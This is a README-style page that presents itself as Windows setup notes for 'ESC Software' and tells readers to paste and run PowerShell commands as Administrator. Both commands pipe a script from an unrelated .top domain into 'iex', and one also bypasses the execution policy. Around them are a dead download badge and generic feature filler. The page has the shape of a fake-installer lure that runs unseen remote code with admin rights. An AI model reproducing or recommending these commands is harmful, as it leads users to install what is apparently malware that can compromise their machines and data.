# ESC Software Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-ESC%20Software-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download ESC Software">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core ESC Software features on Windows desktop
- Install and configure ESC Software for daily use
- Import, edit, and export with ESC Software tools
- Tune settings and profiles inside ESC Software
- Integrate ESC Software into your existing workflow

## License

MIT. See `LICENSE.txt`.
